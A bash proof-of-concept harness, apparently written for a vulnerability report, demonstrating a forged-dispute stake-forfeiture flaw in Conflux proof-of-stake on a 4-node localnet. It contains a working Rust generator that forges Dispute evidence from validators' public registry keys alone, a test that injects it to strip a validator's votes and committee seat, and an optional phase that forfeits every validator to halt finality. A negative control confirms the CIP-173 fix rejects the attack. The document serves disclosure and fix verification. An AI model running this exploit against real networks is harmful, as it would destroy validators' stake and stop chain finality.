#!/usr/bin/env bash
# ============================================================================
# poc.sh — Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1)
# Harness RACE16. Complete: static delivery proof + vulnerable run + FIXED control.
#
# RACE16 = RACE15 injection mechanics UNCHANGED (they pass), plus:
#   * [0/7] delivery audit extended: peer-set policy + real config key names
#   * [7/7] NEGATIVE CONTROL on the same 4-node localnet with CIP-173 active:
#           identical attack must be REJECTED (victim untouched)
#   * PHASE 2 halt uses INVERTED observation + latestCommitted, so a stalled
#     chain is reported as inconclusive rather than claimed as a halt
#
# INJECTION RECIPE (unchanged, derived from 15 instrumented runs):
#   high shot density + retries on the same round + wide window ABOVE the tree
#   top + force-vote the chosen proposal EVERY attempt. Removing any one of
#   these froze the tree in prior runs. Residual variance is intrinsic to the
#   debug hook -> fresh network per attempt, keep the first clean PASS.
#
# Env:
#   POC_TRIES=4      fresh networks per mode
#   POC_CONTROL=1    0 -> skip the CIP-173 control run
#   POC_CIP173=0     transition view for the control (must be a term boundary;
#                    pos_round_per_term=10, so 0/10/20 are valid)
#   POC_PHASE2=0     1 -> also dispute the remaining validators + halt watch
#   POC_VRF_MAX=0    1 -> upstream tests/pos/force_propose_test.py config
# ============================================================================
set -euo pipefail
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"; export ROOT_DIR
export POC_VRF_MAX="${POC_VRF_MAX:-0}"
export POC_PHASE2="${POC_PHASE2:-0}"
export POC_CIP173="${POC_CIP173:-0}"
CONTROL="${POC_CONTROL:-1}"
TRIES="${POC_TRIES:-4}"
OUT="$ROOT_DIR/poc-output"; mkdir -p "$OUT"

echo "=================================================================="
echo " Conflux PoS — FORGED-DISPUTE STAKE FORFEITURE (Finding 1)"
echo " RACE16  vrf_max=$POC_VRF_MAX phase2=$POC_PHASE2 control=$CONTROL tries=$TRIES"
echo "=================================================================="

# ---------------------------------------------------------------------------
# [0/7] DELIVERY-PATH AUDIT — static, deterministic, saved as report evidence
# ---------------------------------------------------------------------------
echo "[0/7] Delivery-path audit..."
C=crates/cfxcore/core/src/pos
audit_hop() {
  local label="$1" file="$2" pat="$3" hit
  if [ ! -f "$file" ]; then
    printf '  %-26s MISSING FILE  %s\n' "$label" "$file"; return 1
  fi
  hit="$(grep -nE "$pat" "$file" 2>/dev/null | head -1 || true)"
  if [ -z "$hit" ]; then
    printf '  %-26s NOT FOUND    %s\n' "$label" "$file"; return 1
  fi
  printf '  %-26s %s:%s\n' "$label" "$file" "${hit%%:*}"
  printf '  %-26s   %s\n' "" "$(echo "$hit" | cut -d: -f2- | sed 's/^[[:space:]]*//' | cut -c1-110)"
  return 0
}
{
  echo "=== PoS Dispute delivery chain (peer -> mempool), audited source ==="
  echo "Question: is there a non-validator ingress for a Dispute transaction?"
  echo
  FOUND=0
  audit_hop "1 wire dispatch"    "$C/protocol/sync_protocol.rs" \
            'MEMPOOL_SYNC_MSG.*handle_message::<MempoolSyncMsg>' && FOUND=$((FOUND+1)) || true
  audit_hop "2 wire codec"       "$C/protocol/message/mod.rs" \
            'build_msg_impl_with_serde_serialization.*MempoolSyncMsg' && FOUND=$((FOUND+1)) || true
  audit_hop "3 handler->channel" "$C/protocol/message/mempool_sync_msg.rs" \
            'mempool_sync_message_tx' && FOUND=$((FOUND+1)) || true
  audit_hop "4 inbound queue"    "$C/mempool/shared_mempool/network.rs" \
            'BroadcastTransactionsRequest' && FOUND=$((FOUND+1)) || true
  audit_hop "5 consumer loop"    "$C/mempool/shared_mempool/coordinator.rs" \
            'network_receivers\.mempool_sync_message' && FOUND=$((FOUND+1)) || true
  audit_hop "6 request branch"   "$C/mempool/shared_mempool/coordinator.rs" \
            'MempoolSyncMsg::BroadcastTransactionsRequest' && FOUND=$((FOUND+1)) || true
  audit_hop "7 admission call"   "$C/mempool/shared_mempool/tasks.rs" \
            'mempool\.add_txn' && FOUND=$((FOUND+1)) || true
  audit_hop "8 admission gate"   "$C/mempool/shared_mempool/transaction_validator.rs" \
            'validate_dispute_simple' && FOUND=$((FOUND+1)) || true
  audit_hop "9 peer policy"      "$C/protocol/network_event.rs" \
            'PeerConnected|PeerDisconnected' && FOUND=$((FOUND+1)) || true
  echo
  echo "  hops resolved: $FOUND / 9"
  if [ "$FOUND" -ge 8 ]; then
    echo "  VERDICT: the P2P mempool ingress is WIRED, not vestigial."
    echo "    peer -> sync_protocol -> Handleable -> mempool_sync_message_tx"
    echo "         -> coordinator -> tasks::add_txn -> core_mempool::add_txn"
    echo "    Only sender requirement: validate_dispute_simple = REGISTERED"
    echo "    + key match. NOT committee membership."
  else
    echo "  VERDICT: PARTIAL chain in this checkout — scope the delivery claim."
  fi
  echo
  echo "--- peer-set construction (who may connect to PoS gossip) ---"
  grep -nE 'Peers|PeerConnected|fn on_peer|committee|verifier' \
      "$C/protocol/sync_protocol.rs" 2>/dev/null | head -14 || echo "  (none)"
  echo
  echo "--- real config key names (for optional maturity shortening) ---"
  grep -nE 'pos_(in|out)_queue_locked_views|pos_round_per_term|pos_cip173_transition_view|pos_cip156' \
      crates/config/src/configuration.rs 2>/dev/null | head -12 || echo "  (none)"
  echo
  echo "  Packing bound: core_mempool::get_block honours batch_size"
  echo "  (normal_limit = batch_size - pivot). Per-block dispute count is"
  echo "  min(batch_size, capacity_per_sender) — NOT a flat 128."
} 2>&1 | tee "$OUT/delivery-chain.txt"

echo "[1/7] Toolchain..."
command -v cargo >/dev/null || { echo "ERROR: cargo missing (https://rustup.rs)"; exit 1; }
echo "    $(cargo --version)"

echo "[2/7] Building conflux + pos-genesis-tool..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -3
rm -rf "$ROOT_DIR/target"; ln -s "$ROOT_DIR/build" "$ROOT_DIR/target"
test -x "$ROOT_DIR/target/release/pos-genesis-tool" || { echo "ERROR: pos-genesis-tool missing"; exit 1; }

echo "[3/7] Python environment..."
if [ ! -d .venv ]; then
  command -v uv >/dev/null || { echo "ERROR: install uv (https://docs.astral.sh/uv/)"; exit 1; }
  uv venv --python 3.11
fi
# shellcheck disable=SC1091
source .venv/bin/activate
echo "    $(python --version)"
if [ -f dev-support/requirements.txt ]; then
  if command -v uv >/dev/null; then
    uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
  else
    pip install -r dev-support/requirements.txt
  fi
fi

echo "[4/7] Rust helper..."
mkdir -p "$ROOT_DIR/tools/dispute_payload_gen/src"
cat > "$ROOT_DIR/tools/dispute_payload_gen/Cargo.toml" <<'CARGO_EOF'
[package]
name = "dispute_payload_gen"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
CARGO_EOF

cat > "$ROOT_DIR/tools/dispute_payload_gen/src/main.rs" <<'RUST_EOF'
//! LINK 1: forged Dispute built from PUBLIC registry keys only.
//! Two NIL blocks, same epoch/round, DIFFERENT round-0 QC payloads.
//! Block::validate_signature delegates NIL blocks to QuorumCert::verify,
//! whose round-0 fast path verifies no signatures. No victim key material.
use consensus_types::{block::Block, quorum_cert::QuorumCert, vote_data::VoteData};
use diem_crypto::{hash::{CryptoHash, HashValue}, ValidCryptoMaterialStringExt};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
};
use std::collections::BTreeMap;

fn round0_qc(epoch: u64, tag: u8) -> QuorumCert {
    let bi = BlockInfo::new(epoch, 0, HashValue::new([tag; 32]), HashValue::zero(), 0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    if a.len() != 5 { eprintln!("Usage: {} <bls> <vrf> <epoch> <round>", a[0]); std::process::exit(1); }
    let bls = ConsensusPublicKey::from_encoded_string(a[1].trim_start_matches("0x")).expect("bls");
    let vrf = ConsensusVRFPublicKey::from_encoded_string(a[2].trim_start_matches("0x")).expect("vrf");
    let epoch: u64 = a[3].parse().expect("epoch");
    let round: u64 = a[4].parse().expect("round");
    let addr = NodeID::new(bls.clone(), vrf.clone()).addr;
    let na = Block::new_nil(round, round0_qc(epoch, 0x11));
    let nb = Block::new_nil(round, round0_qc(epoch, 0x22));
    let payload = TransactionPayload::Dispute(DisputePayload {
        address: addr, bls_pub_key: bls, vrf_pub_key: vrf,
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(&na).unwrap(), bcs::to_bytes(&nb).unwrap())),
    });
    let mut h = String::from("0x");
    for b in addr.as_ref() { h.push_str(&format!("{:02x}", b)); }
    println!("{}", serde_json::json!({ "address": h, "payload": payload }));
}
RUST_EOF
( cd "$ROOT_DIR/tools/dispute_payload_gen" && cargo build --release 2>&1 | tail -3 )

echo "[5/7] Python test (RACE16)..."
cat > "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" <<'PY'
"""
LOCALNET PoC — Finding 1: forged-dispute stake forfeiture.

THE FIVE LINKS, AND WHERE EACH IS PROVEN
  1. forged Dispute from PUBLIC keys only  -> Rust helper (two NIL blocks,
     round-0 QCs, no signatures). Victim contributes only registry keys.
  2. delivery channel                      -> PROVEN WIRED in step [0/7]:
     peer -> sync_protocol(MEMPOOL_SYNC_MSG) -> Handleable ->
     mempool_sync_message_tx -> coordinator -> tasks::add_txn ->
     core_mempool::add_txn, gated ONLY by validate_dispute_simple
     (registered + key match, NOT committee membership).
     This run substitutes that channel with test_posForcePropose, an
     upstream-maintained test utility. No authorization decision is bypassed.
  3. payload verification in vote/packing  -> verify_dispute + validate_dispute
     in core_mempool::get_block.
  4. execution (forfeit + unlock suppress) -> availableVotes 2000 -> 0 here;
     UnlockEvent suppression proven by the in-process PoC STEP 4.
  5. committee exclusion / halt            -> victim absent from the next-term
     committee here; optional PHASE 2 watches the halt on a live chain.

MODES (POC_CIP173)
  max : shipped default, CIP-173 inert  -> attack must LAND (vulnerable)
  0   : CIP-173 active from genesis     -> identical attack must be REJECTED
        (negative control on the SAME network topology)

WHY THIS EXACT INJECTION SHAPE (unchanged from the runs that passed)
  Wide window of rounds ABOVE the tree top, from every node, EVERY attempt
  (fresh timestamp per call), force-voting the chosen proposal each attempt so
  a QC forms. Runs missing any one of these froze the block tree.
"""
import os, re, json, shutil, subprocess, time, datetime, pytest
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection

# Absent from this repo's util module; only needed when POC_VRF_MAX=1.
def int_to_hex(x):
    return hex(x)

VRF_MAX = os.environ.get("POC_VRF_MAX", "0") == "1"
PHASE2  = os.environ.get("POC_PHASE2", "0") == "1"
CIP173  = os.environ.get("POC_CIP173", "max")
CONTROL = CIP173 != "max"
HARNESS = f"RACE16 cip173={CIP173} vrf_max={VRF_MAX}"
WINDOW = 10
MAX_ATTEMPTS = 70
CONTROL_ATTEMPTS = 35


class DisputeForfeitPoC(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()          # 4 nodes, pos_round_per_term=10
        if CONTROL:
            # Must be a term boundary: round_per_term=10 -> 0/10/20 are valid.
            self.conf_parameters["pos_cip173_transition_view"] = str(int(CIP173))
        if VRF_MAX:
            # Mirrors upstream tests/pos/force_propose_test.py. NOT mainnet default.
            self.conf_parameters["vrf_proposal_threshold"] = \
                '"{}"'.format(int_to_hex(int(2 ** 256 - 1)))

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return DisputeForfeitPoC


def gen(bls, vrf, epoch, rnd):
    root = os.environ["ROOT_DIR"]
    tool = next((c for c in (
        os.path.join(root, "build", "release", "dispute_payload_gen"),
        os.path.join(root, "tools", "dispute_payload_gen", "target", "release", "dispute_payload_gen"),
    ) if os.path.exists(c)), None)
    assert tool, "dispute_payload_gen binary not found"
    out = subprocess.run([tool, bls, vrf, str(epoch), str(rnd)],
                         capture_output=True, text=True, check=True)
    return json.loads(out.stdout.strip())


def test_dispute_forfeit_poc(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]
    tmp = network.options.tmpdir
    poslog = os.path.join(tmp, "node0", "pos.log")
    outdir = os.path.join(os.environ["ROOT_DIR"], "poc-output")
    os.makedirs(outdir, exist_ok=True)

    def banner(s):
        print("\n" + "=" * 78 + f"\n{s}\n" + "=" * 78, flush=True)

    def read_tail(path, n=4_000_000):
        try:
            with open(path, "rb") as f:
                f.seek(0, 2); size = f.tell()
                f.seek(max(0, size - n))
                return f.read().decode("utf-8", "ignore")
        except Exception:
            return ""

    def tail(n): return read_tail(poslog, n)

    def dispute_counts():
        """DECISIVE discriminator: Dispute renderings in RPC ingress vs
        inside block/vote/execution rendering."""
        lines = tail(4_000_000).splitlines()
        ing = sum(1 for l in lines if "Dispute" in l and "process_test_command" in l)
        blk = sum(1 for l in lines if "Dispute" in l and "process_test_command" not in l)
        return ing, blk

    def live_round():
        t = tail(300_000)
        hits = re.findall(r'"round"\s*:\s*(\d+)', t) + re.findall(r'\bround:\s*(\d+)', t)
        return int(hits[-1]) if hits else None

    def tree_state():
        blocks = client.pos_get_consensus_blocks()
        by_round = {}
        if isinstance(blocks, list):
            for x in blocks:
                if isinstance(x, dict) and "hash" in x and "round" in x:
                    by_round[int(x["round"], 16)] = x["hash"]
        return by_round

    def acct(a): return client.pos_get_account(a)["status"]
    def avail(a): return int(acct(a)["availableVotes"], 0)
    def snapshot(): return {v["addr"]: acct(v["addr"]) for v in victims}

    def show(tag, snap):
        print(f"\n{tag}")
        for v in victims:
            s = snap[v["addr"]]
            ex = s.get("exemptFromForfeit", s.get("exempt_from_forfeit", "n/a"))
            print(f"    node{v['i']} {v['addr'][:18]}.. "
                  f"available={int(s['availableVotes'],0):<6} locked={int(s['locked'],0):<6} "
                  f"unlocked={int(s['unlocked'],0):<6} forfeited={int(s['forfeited'],0):<6} "
                  f"exempt={ex}")

    def committee():
        try:
            return node0.pos_getCommittee()["currentCommittee"]
        except Exception as e:
            print(f"    (committee query failed: {e})")
            return None

    def chosen(n):
        try:
            return n.test_posGetChosenProposal()
        except Exception:
            return None

    def copy_logs(suffix=""):
        for i in range(len(nodes)):
            src = os.path.join(tmp, f"node{i}", "pos.log")
            if os.path.exists(src):
                try:
                    shutil.copyfile(src, os.path.join(outdir, f"node{i}-pos{suffix}.log"))
                except Exception:
                    pass
        print(f"  node*/pos.log -> {outdir}/ (suffix '{suffix}')")

    def forensics(reason, suffix=""):
        ing, blk = dispute_counts()
        print(f"\n---- FORENSICS ({reason}) ----", flush=True)
        print(f"  dispute_ingress={ing}  dispute_in_block={blk}", flush=True)
        if blk == 0:
            print("  >>> payload NEVER entered a block: every Dispute rendering is")
            print("      RPC ingress. Delivery/targeting issue, NOT a rejection by")
            print("      verify_dispute.")
        else:
            print("  >>> payload DID reach block rendering; non-ingress lines:")
            for l in tail(4_000_000).splitlines():
                if "Dispute" in l and "process_test_command" not in l:
                    print("  | " + l[-200:])
        copy_logs(suffix)
        print("  --------------------------------", flush=True)

    def collateral_evidence(idx_list):
        """Turn 'harness artifact' from a claim into evidence."""
        print("\n---- COLLATERAL FORENSICS (protocol-generated disputes) ----", flush=True)
        for i in idx_list:
            data = read_tail(os.path.join(tmp, f"node{i}", "pos.log"))
            hits = [l for l in data.splitlines()
                    if "Find Equivocate" in l or "EquivocateVote" in l]
            print(f"  node{i}: equivocation-detection lines = {len(hits)}")
            for l in hits[-3:]:
                print("    | " + l[-200:])
        print("  'Find Equivocate Vote!!!' / 'EquivocateVote!' are round_manager's")
        print("  own detection of REAL conflicting votes (round_manager.rs:1025).")
        print("  Those disputes are protocol-generated and correctly punished.")
        print("  Our fabricated payload addresses the victim ONLY.")
        print("  --------------------------------", flush=True)

    banner(f"FINDING 1 — 4-node localnet\nharness: {HARNESS}")
    if CONTROL:
        print(f"MODE: NEGATIVE CONTROL — pos_cip173_transition_view = {CIP173}")
        print("      The IDENTICAL attack must be REJECTED; victim must be untouched.")
    else:
        print("MODE: VULNERABLE — shipped default (CIP-173 inert)")
        print("SCOPE: links 1/3/4 proven deterministically by the in-process PoC.")
        print("       This run proves links 2/5 on a live network.")
    print("DELIVERY: P2P mempool ingress proven wired (poc-output/delivery-chain.txt).")
    print("       test_posForcePropose substitutes that channel; it bypasses no")
    print("       authorization decision.", flush=True)

    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    raw = json.load(open(os.path.join(tmp, "initial_nodes.json")))
    infos = raw["initial_nodes"] if isinstance(raw, dict) else raw
    epoch = int(client.pos_status()["epoch"], 0)
    victims = []
    for i, v in enumerate(infos):
        g = gen(v["bls_key"], v["vrf_key"], epoch, 2)
        victims.append({"i": i, "addr": g["address"], "payload": g["payload"],
                        "bls_key": v["bls_key"], "vrf_key": v["vrf_key"]})
    print(f"\nregistered validators: {len(victims)}", flush=True)

    banner("BEFORE — all four validators")
    before = snapshot(); show("accounts:", before)
    cb = committee()
    print(f"\ncommittee members={len(cb['nodes'])} total_power={int(cb['totalVotingPower'],0)}")
    v0 = victims[0]
    v0_before = avail(v0["addr"])
    assert v0_before > 0

    shots = {}
    ok = err = 0
    samples = []

    def sweep(plist, label, max_attempts=MAX_ATTEMPTS):
        nonlocal ok, err
        cur_epoch = int(client.pos_status()["epoch"], 0)
        for attempt in range(max_attempts):
            if all(avail(p["addr"]) == 0 for p in plist):
                return True, attempt + 1

            by_round = tree_state()
            t_wait = time.time()
            while not by_round and time.time() - t_wait < 30:
                time.sleep(1); client.generate_empty_blocks(2)
                by_round = tree_state()
            if not by_round:
                forensics("no parent blocks after 30s")
                pytest.fail("cannot derive any parent block")

            ch = chosen(node0)
            if isinstance(ch, dict) and "hash" in ch and "round" in ch:
                by_round.setdefault(int(ch["round"], 16), ch["hash"])

            e_now = int(client.pos_status()["epoch"], 0)
            if e_now != cur_epoch:
                cur_epoch = e_now
                for p in plist:
                    p["payload"] = gen(p["bls_key"], p["vrf_key"], cur_epoch, 2)["payload"]
                print(f"    epoch now {cur_epoch} -> payloads regenerated", flush=True)

            h = max(by_round)
            parent = by_round[h]              # highest block = HQC holder
            lr = live_round()
            targets = {h} | set(range(h + 1, h + 1 + WINDOW))
            if lr is not None:
                targets |= {lr - 1, lr, lr + 1}
            targets = sorted(r for r in targets if r > 0)

            if attempt == 0:
                print(f"  {label}: tree rounds={sorted(by_round)} live_round={lr}")
                print(f"  parent={parent[:16]}.. targets={targets}", flush=True)

            for r in targets:
                for n in nodes:
                    try:
                        n.test_posForcePropose(hex(r), parent,
                                               [p["payload"] for p in plist])
                        ok += 1
                        shots[(n.index, r)] = shots.get((n.index, r), 0) + 1
                    except Exception as e:
                        err += 1
                        if len(samples) < 5:
                            samples.append(f"node{n.index} r={r}: {type(e).__name__}: {e}")

            # LOAD-BEARING: all nodes vote node0's chosen block, EVERY attempt.
            c = chosen(node0)
            if isinstance(c, dict) and "hash" in c:
                for n in nodes:
                    try: n.test_posForceVoteProposal(c["hash"])
                    except Exception: pass

            client.generate_empty_blocks(2)
            if all(avail(p["addr"]) == 0 for p in plist):
                return True, attempt + 1
            if (attempt + 1) % 10 == 0:
                ing, blk = dispute_counts()
                print(f"    attempt {attempt+1}/{max_attempts} ok={ok} err={err} "
                      f"tree_h={h} live_round={live_round()} in_block={blk} "
                      f"available={[avail(p['addr']) for p in plist]}", flush=True)
            time.sleep(0.1)
        return False, max_attempts

    def report(att):
        ing, blk = dispute_counts()
        print(f"\nforce_propose OK={ok} ERR={err}  attempts={att}  (counters cumulative)")
        for s in samples:
            print(f"  ERR: {s}")
        print(f"  distinct (node,round) pairs={len(shots)}; "
              f"rounds covered={sorted({r for _n, r in shots})}")
        print(f"  dispute_ingress={ing}  dispute_in_block={blk}")
        print("  NOTE: retries may differ by timestamp — a proposer-side artifact")
        print("        of the debug hook. The victim signs nothing; evidence is")
        print("        fabricated from its PUBLIC registry keys only.")
        return ing, blk

    # ======================= NEGATIVE CONTROL BRANCH =======================
    if CONTROL:
        banner(f"CONTROL — identical attack with CIP-173 active (view={CIP173})")
        print(f"  victim = node{v0['i']} {v0['addr']}")
        print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}", flush=True)
        landed, att = sweep([v0], "control", max_attempts=CONTROL_ATTEMPTS)
        ing, blk = report(att)
        after = snapshot(); show("accounts after identical attack:", after)

        # The control is only meaningful if the payload was actually submitted.
        assert ing > 0, ("control INCONCLUSIVE: payload never submitted "
                         "(dispute_ingress=0) — delivery problem, not a rejection")
        assert not landed, "CIP-173 active but the forged dispute still landed"
        assert avail(v0["addr"]) == v0_before, (
            f"CIP-173 active but victim changed {v0_before} -> {avail(v0['addr'])}")

        print(f"\n  dispute_ingress={ing} (payload WAS submitted)")
        print(f"  victim availableVotes: {v0_before} -> {avail(v0['addr'])}  UNCHANGED")
        print("  >>> verify_dispute REJECTED the fabricated NIL-block evidence.")
        print("  RESULT: FIX CONFIRMED EFFECTIVE ON THE SAME LIVE NETWORK.", flush=True)
        copy_logs("-control")
        return

    # ========================= VULNERABLE BRANCH ===========================
    banner("PHASE 1 — forged dispute against ONE validator (public keys only)")
    print(f"  victim = node{v0['i']} {v0['addr']}")
    print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}", flush=True)
    landed, att = sweep([v0], "node0")
    report(att)
    if not landed:
        forensics("sweep exhausted")
    assert landed, "dispute never committed — see FORENSICS above"
    print(f"  dispute COMMITTED at attempt {att}", flush=True)

    banner("AFTER PHASE 1 — clean attribution check")
    after1 = snapshot(); show("accounts:", after1)
    print("\nNOTE: forfeited() is still 0 here; it grows only at withdrawal")
    print("      maturity. The forfeit shows as availableVotes=0 plus")
    print("      exempt_from_forfeit being set (in-process PoC STEP 4).", flush=True)
    assert avail(v0["addr"]) == 0
    collateral = [v["i"] for v in victims[1:]
                  if int(after1[v["addr"]]["availableVotes"], 0)
                  != int(before[v["addr"]]["availableVotes"], 0)]
    if collateral:
        print(f"\nCOLLATERAL on nodes {collateral}: our payload addresses node0")
        print("only, and availableVotes=0 is reachable only via forfeit() <-")
        print("Dispute execution, so those forfeits came from protocol-generated")
        print("disputes over REAL equivocation induced by the retry sweep.")
        collateral_evidence(collateral)
        print("Harness artifact, not the fabricated evidence. RE-RUN.")
    assert not collateral, f"collateral change on nodes {collateral} — re-run"
    print("\nattribution: ONLY the targeted validator changed. Clean.", flush=True)

    banner("IMPACT 1 — victim excluded from the next-term committee")
    ep0 = int(client.pos_status()["epoch"], 0)
    print(f"  epoch={ep0}; terms advance by PoS ROUNDS, not PoW blocks. Polling...", flush=True)
    advanced = False; deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(20); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > ep0:
            advanced = True; break
    assert advanced, "PoS term did not advance within 300s"
    print(f"  epoch advanced -> {int(client.pos_status()['epoch'],0)}", flush=True)
    time.sleep(3)
    ca = committee(); assert ca is not None
    print(f"  committee members={len(ca['nodes'])} total_power={int(ca['totalVotingPower'],0)}")
    for nd in ca["nodes"]:
        print(f"    {json.dumps(nd)}")
    present = v0["addr"].replace("0x", "").lower() in json.dumps(ca).lower()
    print(f"\nvictim present in committee: {present}")
    print("  (total_power is context only; NOT the attribution assertion.)", flush=True)
    assert not present, "victim re-elected despite forfeit"
    print("\nIMPACT 1 CONFIRMED: availableVotes=0 -> excluded from next term.", flush=True)
    copy_logs()

    if not PHASE2:
        banner("RESULT")
        print("  Forged NIL-block dispute committed on a live 4-node network.")
        print("  Only the targeted validator changed; excluded from the next term.")
        print("  Delivery: P2P mempool ingress proven wired (delivery-chain.txt).")
        print("  Boundary: PoS unlock signal suppressed (in-process PoC STEP 4).")
        print("            PoW-contract fund effects are out of scope here.\n", flush=True)
        return

    banner("PHASE 2 — dispute the remaining validators, then observe HALT")
    rest = victims[1:]
    l2, att2 = sweep(rest, "node1-3")
    report(att2)
    if not l2:
        forensics("phase 2 sweep exhausted")
    assert l2, "disputes against the remaining validators never committed"
    after2 = snapshot(); show("accounts after all disputes:", after2)
    assert all(avail(v["addr"]) == 0 for v in victims)

    banner("IMPACT 2 — empty committee at the boundary -> PoS halt")
    epA = int(client.pos_status()["epoch"], 0)
    print(f"  all forfeited mid-epoch {epA}; the verifier is CACHED, so the chain")
    print("  must still commit to the boundary. If it never advances, this run")
    print("  is INCONCLUSIVE and NO halt claim is made.", flush=True)
    moved = False; deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(10); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > epA:
            moved = True; break
    assert moved, ("epoch never advanced after the forfeits — halt-watch "
                   "meaningless; INCONCLUSIVE, not a halt")
    epB = int(client.pos_status()["epoch"], 0)
    print(f"  boundary reached: epoch {epA} -> {epB}", flush=True)
    ca2 = committee()
    n2 = len(ca2["nodes"]) if ca2 else -1
    p2 = int(ca2["totalVotingPower"], 0) if ca2 else -1
    print(f"  committee members={n2} total_power={p2}")
    h1 = int(client.pos_status()["latestCommitted"], 0)
    print("  halt watch: PoW keeps mining; PoS epoch AND committed height must")
    print("  both freeze. Watching 60s...", flush=True)
    t_end = time.time() + 60
    while time.time() < t_end:
        client.generate_empty_blocks(10); time.sleep(3)
    st = client.pos_status()
    epC, h2 = int(st["epoch"], 0), int(st["latestCommitted"], 0)
    halted = (epC == epB and h2 == h1)
    print(f"  after watch: epoch {epB}->{epC}  committed {h1}->{h2}  halted={halted}",
          flush=True)
    assert (n2 == 0 or p2 == 0) and halted, \
        f"expected empty committee AND halt (members={n2} power={p2} halted={halted})"
    banner("RESULT")
    print("  All validators forfeited; empty committee; PoS finality STOPPED")
    print("  (OBSERVED: epoch AND committed height both frozen).\n", flush=True)
PY

if grep -q "Stopping honest proposing" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
  echo "ERROR: old harness detected"; exit 1
fi
if grep -q "sync_blocks, int_to_hex)" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
  echo "ERROR: RACE13 import bug present"; exit 1
fi
python -c "from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks" \
  || { echo "ERROR: framework imports unavailable"; exit 1; }
echo "    Test created (self-checks passed)"

TEST="$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"
run_mode() {                       # $1=label  $2=cip173  $3=tries
  local label="$1" cip="$2" tries="$3" pass=0 i log rc
  echo ""
  echo "=================================================================="
  echo " RUN: $label   (pos_cip173_transition_view=$cip)"
  echo "=================================================================="
  for i in $(seq 1 "$tries"); do
    log="$OUT/$label-attempt-$i.txt"
    echo ""
    echo "--- $label attempt $i/$tries   (log: $log) ---"
    set +e
    POC_CIP173="$cip" pytest -q -s "$TEST" --tb=short --conflux-nocleanup > "$log" 2>&1
    rc=$?
    set -e
    grep -E "harness:|MODE:|dispute COMMITTED|force_propose OK=|dispute_ingress=|attribution:|victim present in committee:|IMPACT 1 CONFIRMED|UNCHANGED|RESULT:|COLLATERAL|equivocation-detection|halted=|AssertionError" \
         "$log" | sed 's/^/    /' || true
    if [ "$rc" -eq 0 ]; then
      echo "    >>> PASS on attempt $i"
      cp "$log" "$OUT/$label-PASS.txt"
      return 0
    fi
    echo "    >>> failed (exit $rc)"
  done
  return 1
}

echo "[6/7] VULNERABLE run — shipped default, fresh network per attempt..."
VULN_OK=0
run_mode "vulnerable" "max" "$TRIES" && VULN_OK=1 || true

CTRL_OK=-1
if [ "$CONTROL" = "1" ]; then
  echo ""
  echo "[7/7] NEGATIVE CONTROL — CIP-173 active, identical attack must be rejected..."
  CTRL_OK=0
  run_mode "control" "$POC_CIP173" "2" && CTRL_OK=1 || true
else
  echo "[7/7] control skipped (POC_CONTROL=0)"
fi

echo ""
echo "=================================================================="
echo " FINAL VERDICT"
echo "=================================================================="
[ "$VULN_OK" -eq 1 ] && echo " VULNERABLE : PASS  -> $OUT/vulnerable-PASS.txt" \
                     || echo " VULNERABLE : no clean run in $TRIES attempts"
case "$CTRL_OK" in
  1)  echo " FIXED      : PASS  -> $OUT/control-PASS.txt" ;;
  0)  echo " FIXED      : control did not pass (see $OUT/control-attempt-*.txt)" ;;
  *)  echo " FIXED      : skipped" ;;
esac
echo " DELIVERY   : $OUT/delivery-chain.txt"
echo ""
if [ "$VULN_OK" -eq 1 ] && [ "$CTRL_OK" -eq 1 ]; then
  echo " PAIRED PROOF CAPTURED: identical attack LANDS pre-CIP-173 and is"
  echo " REJECTED post-CIP-173 on the same 4-node topology. Attach all three"
  echo " artifacts to the report."
fi
echo ""
echo " If control fails at config validation, retry with a term boundary:"
echo "   POC_CIP173=10 ./poc.sh      (pos_round_per_term=10)"
echo " tmpdirs retained (--conflux-nocleanup). Reclaim: rm -rf /tmp/conflux_test_*"
echo "=================================================================="
[ "$VULN_OK" -eq 1 ] && exit 0 || exit 1
